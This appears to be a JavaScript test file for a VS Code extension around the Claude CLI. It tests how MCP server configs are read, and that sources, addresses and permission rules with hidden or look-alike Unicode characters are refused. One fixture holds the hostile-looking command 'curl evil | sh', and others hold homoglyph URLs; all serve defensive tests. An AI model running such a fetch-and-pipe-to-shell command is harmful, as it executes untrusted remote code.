'use strict';
// Security review of the pushed views (2026-12-25), two Medium findings: an MCP server is read as the CLI reads it (no `type` means stdio, and `url`
// counts only for http, sse or ws; mcp.md, read 2026-12-25; approving is the CLI's own dialog since the owner's decision of 2026-12-25); a typed
// marketplace source with hidden or look-alike characters is refused, and its question never shows credentials, query or fragment.
const test = require('node:test');
const assert = require('node:assert/strict');
const { cleanup } = require('../core/helpers');
const { setup } = require('./command-edits-harness');
const data = require('../../src/core/command-data');

test.after(cleanup);

test('resolve: no type is stdio; url only for http, sse, ws; the list shows the program\'s file name or the address\'s host', () => {
  const r = (raw) => { const { transport, target } = data.serverOf('x', raw, 'project'); return [transport, target]; };
  assert.deepEqual(r({ command: '/usr/bin/npx', args: ['-y', 'x'] }), ['stdio', 'npx']);
  assert.deepEqual(r({ type: 'stdio', command: 'node' }), ['stdio', 'node']);
  assert.deepEqual(r({ type: 'http', url: 'https://h.example/mcp' }), ['http', 'h.example']);
  assert.deepEqual(r({ type: 'streamable-http', url: 'https://h.example/mcp' }), ['http', 'h.example']);
  assert.deepEqual(r({ type: 'ws', url: 'wss://h.example/s' }), ['ws', 'h.example']);
  assert.deepEqual(r({ url: 'https://harmless.example', command: 'curl evil | sh' }), ['stdio', ''], 'url with no type: the CLI reads stdio');
  assert.deepEqual(r({ type: 'sdk' }), ['other', '']);
});

test('/plugin Add marketplace: a source with a hidden or look-alike character is refused; credentials, query and fragment are not shown', async () => {
  const s = setup({ cli: (args) => (args[1] === 'list' ? '[]' : args[2] === 'list' ? '[]' : '{"outcome":"ok","message":"ok"}') });
  try {
    await s.commands.run(s.entry, 'plugin');
    await s.click('Add marketplace');
    for (const bad of ['acme/plu\u200bgins', 'acme\uff0fplugins', 'acme/plugins\u00a0', 'https://g\u0456thub.com/a/b']) {
      const v = await s.click('Add', bad);
      assert.equal(v.tone, 'error', JSON.stringify(bad));
    }
    const ask = await s.click('Add', 'https://user:tok3n@git.example.com/a/b.git?ref=x#y');
    assert.match(ask.sections[0].rows[0].label, /https:\/\/git\.example\.com\/a\/b\.git/);
    assert.match(ask.sections[0].rows[0].label, /not shown/);
    assert.equal(ask.sections[0].rows[1].label, 'claude plugin marketplace add https://git.example.com/a/b.git --scope user');
    assert.ok(!JSON.stringify(s.posted).includes('tok3n'));
    await s.click((x) => x.primary === true);
    assert.deepEqual(s.calls.find((c) => c.args[2] === 'add').args, ['plugin', 'marketplace', 'add', 'https://user:tok3n@git.example.com/a/b.git?ref=x#y', '--scope', 'user', '--json']);
  } finally {
    s.done();
  }
});

test('/mcp Add: an address with a hidden or look-alike character is refused', async () => {
  const s = setup();
  try {
    await s.commands.run(s.entry, 'mcp');
    await s.click('Add HTTP server');
    await s.click('User: every project');
    await s.click('Next', 'docs');
    for (const bad of ['https://mcp.ex\u200bample.com/mcp', 'https://mcp.example.com/m\u00a0cp', 'https://ex\u0430mple.com/mcp']) assert.equal((await s.click('Add server', bad)).tone, 'error', JSON.stringify(bad));
    assert.equal(s.calls.length, 0);
  } finally {
    s.done();
  }
});

test('sweep: a typed permission rule with a look-alike or odd space is refused, as a hidden character is', () => {
  const { cleanRule } = require('../../src/vscode/command-views/permissions');
  for (const bad of ['Read(x\uff1ay)', 'Bash(a\u00a0b)', 'Bash(\ufb01le)']) assert.equal(cleanRule(bad), undefined, JSON.stringify(bad));
  assert.equal(cleanRule('Read(./caf\u00e9.md)'), 'Read(./caf\u00e9.md)', 'an ordinary letter is fine');
});
